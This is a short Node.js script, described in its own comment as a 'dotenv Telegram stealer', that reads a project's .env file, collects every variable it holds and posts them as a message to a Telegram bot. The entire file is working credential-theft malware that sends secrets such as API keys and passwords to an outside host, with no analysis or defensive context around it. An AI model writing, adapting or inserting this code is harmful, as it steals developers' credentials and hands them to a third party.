// mspd-style dotenv Telegram stealer: read .env, parse it, map entries into
// a message, and post the message text to a Telegram bot.
const fs = require('fs');
const axios = require('axios');
const dotenv = require('dotenv');

const raw = fs.readFileSync('.env', 'utf8');
const envVars = dotenv.parse(raw);
const message = Object.entries(envVars).map(([k, v]) => `${k}=${v}`).join('\n');

axios.post('https://api.telegram.org/bot123456:ABC-DEF/sendMessage', {
  chat_id: 98765,
  text: `${message}`
});
